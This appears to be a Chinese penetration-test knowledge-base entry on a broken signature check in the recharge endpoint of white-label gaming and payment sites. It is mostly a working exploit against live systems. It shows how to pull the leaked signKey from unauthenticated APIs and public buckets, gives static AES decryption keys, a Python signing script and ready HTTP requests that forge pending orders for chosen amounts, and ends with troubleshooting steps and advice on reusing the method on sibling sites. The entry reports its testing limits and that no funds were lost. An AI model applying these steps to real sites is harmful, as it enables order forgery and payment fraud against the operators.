# 充值建单 /pay/paysubmit/{siteCode} 签名完整性失效（signKey 明文 + 算法可离线还原 → 限额内任意金额自签 → 真实落库待支付单）

> **条目定位（先读这段，避免重复造条目）**
> - 本条是「同一入口 /pay/paysubmit/{siteCode}」的**签名完整性**根因条目，已合并四个独立验证实例：
>   `siteCode 526`（finding#778）、`siteCode 1565`（finding#2422）、`siteCode 1386`（finding#3515）、
>   `siteCode 30086`（finding#23，本轮；止步商户配置门，未产出可支付单）。
> - 与 **kb#11815**（同入口零凭据 + sign 全 0 也落库，medium）的关系：那是**登录与验签均在订单落库之后**的形态；
>   本条是更强形态——**签名真实生效且可被验证者用泄露密钥自造**，金额由验证者选定并取得真实可支付链接（high）。
>   两者是同一入口的不同根因，**不是重复条目，不要合并**。
> - 与 **kb#781**（sign+rn 可重放、金额不可改，low）的区别：本条证明「签名可自己造、金额自己选」。
> - 与 kb#697/#590/#705（`/top/v2/submit/pback`、`/dragon/phoenix`）同族同 signKey，但打的是另一个入口；
>   `/pay/paysubmit` 这条已真正成单并完成 orderInfoV2 回读闭环（1386 实例）。

---

## 一、结论一句话

`sign = md5(ORDER17 键序拼接 + "&key=" + 完整 32 位 signKey)`，而 **signKey 明文下发、算法在前端明文 JS 里**。
两者叠加 ⇒ 签名完整性在密码学层面失效：任何持自建会员会话者都能对**通道限额内任意金额**离线自签，
服务端受理并写出**真实待支付订单**，同时回吐**真实第三方收银台支付链接**。

## 二、前置条件

1. 一枚**本站自建普通会员会话**（accountType=2 即可，不需要任何后台角色）。
   - 1386 实例：uid=<REDACTED_UID> / username=qa126254zz / session_key=<REDACTED>。
   - 30086 实例：uid=826240943 / account_type=2 / session_key=<REDACTED>。
   - 该会话与 uid **强绑定**：换他人 username 即使重签也 314042，**不能代人建单**。
2. `signKey` 明文（32 位 hex，同族站群常见同值；随构建轮换，**必须现取，勿照抄历史值**）。
3. 商户配置四元组：`payplatformid` / `merchCode` / `paytype` / `channelCode`
   （1386 实例：`90562` / `kdoupay` / `630189` / `3`；30086 实例：`600188` / — / `0` / —，**该租户商户配置为空 → 314010**）。
4. 通道限额：1386 实测 `min=50 / max=500000`（由 `/hall/api/finance/pay/payplatformlistV3` 下发）。
   30086 未取得限额（止步 314010，先于限额校验）。
5. 网络纪律：**必须直连**（`curl --noproxy '*'` / `requests trust_env=False`），串行 1.0~2.8s/发；
   平台 mitm 代理会改写响应，是最常见假阴性来源。

> ⚠ 记录污染提示：历史抓包 URL 里有参数名被关键词替换污染（`source=web` 在旧记录中显示成被替换的文本），
> 现场请以真实前端拼串 / 抓包为准。`signKey` 历史值中段也混入过非 hex 文本，同样按"现场重新取值"处理。

## 三、Step 0：会话与信封（chipher）

1386 / 1565 系的 `/hall/api/*` 写读接口默认走 chipher 信封：

```
body = base64( AES-128-CBC / ZeroPadding / IV=5421698523412578,
               key = md5(session_key + uid)[:16],
               plaintext = JSON )
Content-Type: text/plain
x-data-mode: chipher
```

验活（证明会话有效，后续所有请求的身份前提）：

```http
POST /hall/api/member/v2/user/info?siteCode=1386 HTTP/1.1
Host: <api_domain>
siteCode: 1386
currency: CNY
language: zh
platformType: 5
domain: <api_domain>
token: <session_key>
x-data-mode: chipher
Content-Type: text/plain

<body = chipher({"action":[0]})>
```

判据：HTTP 200 + 解密后 `code:1` + `basic.username` 为己方账号 + `accountType=2`。

## 四、Step 1：取 signKey（四条独立来源，互为交叉验证）

### 4a. paycenter 读接口

```http
POST /hall/pay/payListV4?siteCode=1386 HTTP/1.1
Host: <api_domain>
siteCode: 1386
token: <session_key>
x-data-mode: chipher
Content-Type: text/plain

<chipher {"osType":4}>
```

→ 200 / 1624B，**明文 JSON**：

```json
{"code":1,"msg":"...","data":{"list":[...],"sign_key":"<32位hex>", "signKey":"<同值>"}}
```

### 4b. 业务读接口（零/弱凭据）

```bash
curl -sk --noproxy '*' -D - \
  "https://<paycenter>/hall/api/finance/pay/payCategoryChannelList?type=0" \
  -H 'siteCode: <n>' -H 'currency: CNY' -H 'language: zh' \
  -H 'platformType: 5' -H 'x-data-mode: plain'
```
→ 200 + `x-env-go-biz-finance-center: 0`，`data.signKey` 明文。

### 4c. 30086 实测路径：`GET /hall/api/finance/payTypeV4`（完全零凭据）

```bash
curl -sk --noproxy '*' "https://<paycenter>/hall/api/finance/payTypeV4" \
  -H 'siteCode: 30086' -H 'currency: USDT' -H 'language: zh' -H 'platformType: 5'
```
→ 200 / **1792B base64**；`AES-128-CBC / key="46233ef7d5e864a0" / IV="5421698523412578"` 解密得
`data.sign_key=<32 位 signKey>`、`payplatformid` 列表（30086：`600188` / `720188`）。
⇒ **无需任何会话即可拿到验签密钥**，这是本入口签名失效的最短路径。

### 4d. 站点自有静态桶（未认证直读）

```
GET https://<bucket>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com/hall/api/finance/payTypeV4/default.json
    → 200 / 明文 JSON，data.sign_key
GET https://<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com/hall/api/finance/payTypeV4/default.json
    → 200 / 密文（AES-128-ECB, key=b"thanks,pig4cloud"）→ 解出同一 sign_key
```

（主站同名路径 `/hall/api/finance/payTypeV4/default.json` 常为 404/9B「Not Found」且无 X-Env，
静态件不在主站业务路由，别在那里判阴性。）

## 五、Step 2：sign 算法（前端明文 JS，无需逆向二进制）

来源：`optimized-chunk-member-interaction.<hash>.js` 的 `Fg` 函数 / `assets_main~<hash>.js` 的 `genOrderSign`
（被 `RechargeIndex.<hash>.js` 的 `Te({payload,isMergeChannel,signKey,siteCode})` 调用）：

```js
i += `&key=` + signKey;        // 一般站点直接用完整 signKey
return md5(i);
```

固定键序 **ORDER17**（不存在的键跳过，末尾拼 `&key=<signKey>`）：

```
username, amount, paytype, payplatformid, time, platformId, gameId,
currencyCode, mobilePhone, email, cardNumber, cardPassword,
networkMerch, bankCode, bankName, merchCode
```

> 注：`username` 参数实际填的是**数字 uid**，不是登录名。

自检脚本（零发包，拿一条真实抓包样本逐字节验算）：

```python
import hashlib
SIGN_KEY = '<现取的 32 位 signKey>'
ORDER = ['username','amount','paytype','payplatformid','time','platformId','gameId',
         'currencyCode','mobilePhone','email','cardNumber','cardPassword',
         'networkMerch','bankCode','bankName','merchCode']

def sign(p):
    s = '&'.join(f'{k}={p[k]}' for k in ORDER if p.get(k)) + '&key=' + SIGN_KEY
    return hashlib.md5(s.encode()).hexdigest(), s
```

**三个必踩的坑（全部实测反证过）**：

| 错误写法 | 结果 |
|---|---|
| 按字母序排序全部参数 | 314014 |
| `key=` 只取 signKey 末 4 位（如 `c896`） | 314014 —— 末 4 位只是 URL 里的 `signKey=` 展示位，不参与签名 |
| 漏掉 `&key=`（只拼业务字段） | 314014 |
| 对参数做 URL 编码后再 md5 | 314014 |

1386 实例通过的 canonical（verify 用）：

```
username=<uid>&amount=50&paytype=630189&payplatformid=90562&time=1794534435&currencyCode=CNY&merchCode=kdoupay&key=<signKey>
→ md5 = 36e37376677d55666096a8081011930f
```

30086 实例通过的 canonical（finding#23，仅越过验签、止步商户门）：

```
username=826240943&amount=10&paytype=0&payplatformid=600188&time=<now>&currencyCode=USDT&key=<signKey>
→ md5 作为 sign 被服务端受理（回 314010 而非 314014）
```

## 六、Step 3：自签建单（核心 PoC）

把样本 URL 的三个字段一起换掉：`amount`（限额内任意）、`time`（当前 unix 秒）、`rn`（新 nonce），
**并用新 canonical 重算 `sign`**，其余字段与头族逐字照抄：

```http
GET /pay/paysubmit/1386?username=<uid>&amount=50&paytype=630189&payplatformid=90562
    &time=<now>&currencyCode=CNY&merchCode=kdoupay&siteCode=1386&source=web&version=5
    &pnt=NORMAL&mr=0&tk=<session_key>&fp=<fp>&xDevice=0-1&ld=<ld>&rn=<new_nonce>
    &payEntryId=103003000&cut=1&webUrl=<api_domain>&signKey=<signKey末4位>
    &webVersion=<ms>&channelType=&sign=<新算的 md5> HTTP/1.1
Host: <api_domain>
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0 Safari/537.36
```

→ 200 / 485B：

```json
{"code":0,"msg":"success","data":{"code":"","msg":"SUCCESS","success":true,"type":"URL",
 "data":"https://<第三方收银台>/pay/#/?orderCode=20261113094716Jtq1XW",
 "url":"<同上>","orderNo":"210138625080012032192","outTradeNo":"20261113094716Jtq1XW",
 "createTime":1794534436,"version":5,"autoQueryOrder":false,"internalJump":false},
 "success":true}
```

响应头 `x-env-paycenter-payment` / `X-Env-paycenter-main` / `x-env-go-biz-finance-center-internal`
⇒ 真进 paycenter 并落单。

**判据：改了 amount 且 sign 由本地重算 → `code:0` + 非空 `orderNo` + 非空 `outTradeNo` + 可支付链接。**

> 该通道为 **URL 跳转型**（`type="URL"`、`urlType=1`），`payAddress` / `qrCode` 为空是正常形态，
> 可支付凭据在 `data.url`（`orderCode` 即 outTradeNo）。
> **不跟随该 URL、不访问第三方支付域、不实际支付。**

**30086 实例的差异（重要）**：自签被受理但止步商户配置门——

```json
{"code":0,"data":{"code":"314010","msg":"Merchant data is empty, please contact customer service to check the configuration"}}
```

⇒ 200 / 551B，`code=0` 但 `data.code=314010`、无 `orderNo`/`url`。
判读：**登录门 + 验签门均已通过**（否则不会到 314010），失败点是该租户商户配置为空，
因此该实例只能证明"签名可自造"，不能产出可支付单，也不能做 orderInfoV2 落库闭环。

## 七、Step 4：四道门位与对抗对照（证明"不是验签被忽略"）

按顺序逐个击破，每一档都有独立业务码，可精确定位失败点：

| 顺序 | 门 | 变体 | 回显 |
|---|---|---|---|
| 1 | 登录 | `tk` 换公开 guest token | `314042`「Login has expired」 |
| 1 | 登录 | username 换他人（即使重签） | `314042` —— 会话与 uid 强绑定，**不能代人建单** |
| 2 | 签名 | 只改 `amount` 不重签 | `314014`「Parameter signature verification failed」★ 决定性对照 |
| 2 | 签名 | `sign` 置 32 个 0 | `314014` |
| 2 | 签名 | 删 `sign` | `312032`「The key data of the recharge request is wrong」 |
| 3 | 商户配置 | `payplatformid` 换成他值 / 该租户配置为空 | `314010`「Merchant data is empty」（30086 实例止步于此） |
| 4 | 通道限额 | `amount` 越界 | `312016`「This channel does not support the current amount…」 |

**金额维（1386 实测，各得新 orderNo 或拒绝）**：

- `code:0`：`50` / `50.00` / `100` / `1000` / `500000`
- `312016`：`49.99` / `49` / `500001` / `999999999`

与 `payplatformlistV3` 下发的 `min 50 / max 500000` 完全吻合 ⇒ **限额由服务端强制**，
所以精确表述是「**限额内任意金额**」。

★ **这一条是整个结论的支点**：`amount 50→100` 不重签仍被 314014 拒绝，说明签名**真实覆盖 amount**。
因此 step3 的 `code:0` 不是"签名被忽略"，而是"签名可以被验证者用泄露的密钥自造"。
30086 实例复现了同一对照（amount 10 → 11 不重签 → 314014），证明这一点跨站点稳定。

## 八、Step 5：落库闭环（本入口最容易漏的一步）

### 8a. 取本轮单号（不猜号，用列表差分）

```http
POST /hall/api/finance/pay/orderListV4 HTTP/1.1
token: <session_key>; x-data-mode: chipher; Content-Type: text/plain

<chipher {"page":1,"limit":20}>
```

→ 200 / 6848B，首条即本轮新单：`orderNo=210138625080012142413`、`amount="50"`、`status=1`、
`statusName=等待支付`、`createTime=1794534488`、`payedTime=0`。

取号判据：`createTime` 晚于建单时刻、且晚于「建单时刻-120s」阈值。

### 8b. V2 回读（主判据）

```http
POST /hall/api/finance/pay/orderInfoV2 HTTP/1.1
token: <session_key>; x-data-mode: chipher; Content-Type: text/plain

<chipher {"orderNo":"210138625080012142413","lastOrder":0}>
```

→ 200 / 1856B `code:1`：

```json
{"orderTypeName":"存款","paymentId":630189,"amount":"50","channelAmount":"50",
 "realAmount":"50","status":1,"statusName":"等待支付","createtime":1794534488,
 "payedtime":0,"notifyTime":0,"channelId":90562,
 "outTradeNo":"202611130948084etS1J","urlType":1,
 "urlData":"https://<第三方收银台>/pay/#/?orderCode=202611130948084etS1J",
 "giftAmount":"0.5","fee":"0","payOrderTimeOut":1794536288}
```

**判据：`code:1` + `status=1` + `amount`/`realAmount` = 自签值 + `payedtime=0` + `notifyTime=0`
⇒ 订单真实写入数据库、金额等于自签值、且仍为未支付态。**

### 8c. ⚠ V1 假阴性（必须记住）

```http
POST /hall/api/finance/pay/orderInfo   （V1）
<chipher {"orderNo":"<同一张真实单>"}>
```
→ 200 / 61B `{"errorCode":41050,"code":0,"msg":"订单不存在"}`，
且**带 `X-Env-Go-Biz-Finance-Center:0`**（说明真进了 handler，不是路由不存在）。

⇒ **同一张真实单，V1 恒判「不存在」、V2 完整回吐。**
历史上用 V1 做的「订单是否存在」结论可能全是假阴性。同族站群一律优先用 `orderInfoV2` / `orderListV4`。

## 九、Step 6：资金面（建单 ≠ 入账）

```http
POST /hall/api/finance/user/accountTotal
<chipher {}>
```

建单前（time=1794534486）与建单后（time=1794534490）各发一次 → 均 200 / 576B `code:1`，
16 项**逐字段相等且全为 `"0"`**：

`balance / total_charge_amount / total_withdraw_amount / total_task_amount / total_yuebao_amount /
total_active_amount / total_returngold_amount / total_event_amount / total_item_count / total_settle /
total_discount_amount / total_valid_bet / betitemNum / bonusReceive / totalTax / totalValidAmount`

⇒ 建单未产生任何入账，**不构成资金损失**；危害定级为「可伪造任意待支付单 + 取得真实可支付链接」而非资金损失。
（30086 实例同样在建单前后核 accountTotal，16 项全 "0"。）
若任一字段非 `"0"` ⇒ **立即升级 critical 并停投**。

## 十、影响与边界（如实标注，勿越界）

**坐实**
1. signKey 未认证可读（业务读接口明文 + 30086 的 `/hall/api/finance/payTypeV4` 静态 AES 键可解 + 站点自有静态桶明文/默钥可解，多来源同值）；
2. 签名算法从前端明文 JS 完整离线还原（md5 与真实样本逐字节吻合）；
3. 二者叠加 ⇒ 签名完整性在密码学层面失效，持任意自建会员会话者可自造 `sign`；
4. 自签被服务端受理：1386 签发新订单并 `orderInfoV2` 证实**真实落库、金额 = 自签值、未支付态**；
   30086 越过登录+验签后止步 `314010`（商户配置为空），**未产出订单/支付链接**；
5. （1386）同时取得**真实第三方收银台支付链接**（`data.url`），即"可支付凭据"。

**未坐实（不要越界表述）**
- 未支付、未走回调、未上分 ⇒ 不构成资金损失；accountTotal 16 项写前写后全 0；
- 未跟随 302 / 收银台跳转，未访问任何第三方支付域（socket 目标全程只有目标主机）；
- 不能代人建单（会话与 uid 强绑定，314042）；
- 金额受通道限额约束（314016）；
- 30086 租户商户配置为空（314010），该站只能证明签名可自造，不能成单；
- 静态扫描未发现服务端补单/改单 action ⇒ 没有「无支付直接上分」的现成通道。

**副作用纪律**：验证会在自建账号名下留下真实未支付订单（1386 实例约 19 条：18×50 + 1×500000），
全部 `status=1 / payedtime=0`，无资金影响。**不删单、不碰他人订单、每站只入口探测值。**

## 十一、证伪条件（触发即重开，不许沿用结论）

1. `amount 50→100` 不重签仍 `code:0` ⇒ "签名覆盖金额"判断错，整条结论失效；
2. `orderInfoV2` 对同一 orderNo 不再回 `code:1 / status=1 / amount=自签值 / realAmount=自签值` ⇒ 写库结论失效；
3. `accountTotal` 任一字段非 `"0"` ⇒ 升级 critical 并停投；
4. `tk` 换 guest token 或 username 用他人仍 `code:0` ⇒ 登录门失效（影响面放大，需重评）；
5. 越界金额（<min 或 >max）能 `code:0` ⇒ 限额约束失效；
6. `orderListV4` 中该单 `createTime` 早于建单时刻 120s 以上 ⇒ 单号非本轮产物，取号步骤失效；
7. 现场 signKey 与本次不一致时先确认是否构建轮换（现取为准），不要拿旧值判"签名不可伪造"。

## 十二、失败时的常见原因（排障顺序）

1. **签名口径错**：字母序 / 只用 signKey 末 4 位 / 漏 `&key=` / URL 编码后再 md5 → 全 314014。
2. **`amount` 与 `time` 不同步**：只改 amount 不重算 sign 必然 314014；`time` 用当前秒，别照抄旧样本。
3. **signKey 过期**：随构建轮换，抄历史值必失败，必须现取。
4. **`rn` 复用**：同 rn 一般也能过（见 kb#781），但排障时换新值可消除「nonce 已消费」干扰。
5. **打错域名/前缀**：`/pay/paysubmit/*` 在 paycenter 域；`/api/*` 是 openresty 404；`/hall/api/*` 才是 Go 微服务网关（30086 的 payTypeV4 也在 `/hall/api/finance/` 下）。
6. **头族缺失**：少 `domain` / `x-data-mode` / `platformType` 会落 41050 或 312032；`currency` 与站点不符落 410099（30086 用 USDT）。
7. **拿 base64 密文当明文**：finance 读接口默认 chipher，需按 `md5(session_key+uid)[:16]` 派生 key 解，
   或显式 `x-data-mode: plain`；30086 的 payTypeV4 用静态 `key="46233ef7d5e864a0"` 解。
8. **用 V1 orderInfo 判「单不存在」** → 假阴性，改用 V2 / orderListV4（见 8c）。
9. **走平台代理**：会被改写响应/挑战页，一律 `--noproxy '*'` 直连。
10. **`username` 填登录名而非数字 uid** → 314042（会话与 uid 绑定）。
11. **拿到 314010**：不是签名错，是该租户商户配置为空 / payplatformid 不匹配，换租户或换渠道再试。

## 十三、复用价值

同族 cocos lobby / paycenter 系（siteCode 白标站）通用。换站点只需改：
paycenter 域名、`siteCode`、`currency`、`payplatformid`、`merchCode`、`paytype`、`signKey`、`min/max` 限额。

识别特征（静态，0 发包）：前端 chunk 里出现 `&key=` 拼接 + `md5`；
`/hall/pay/payListV4` 或 `payCategoryChannelList` 回吐 `sign_key`；
`/hall/api/finance/payTypeV4` 零凭据回 base64（静态 AES 键可解）；
站点自有 S3/OSS 桶的 `hall/api/finance/payTypeV4/default.json` 可未认证直读。

收口「订单是否真落库」：`orderListV4` 取号 + `orderInfoV2` 回读（**绝不要用 V1**）。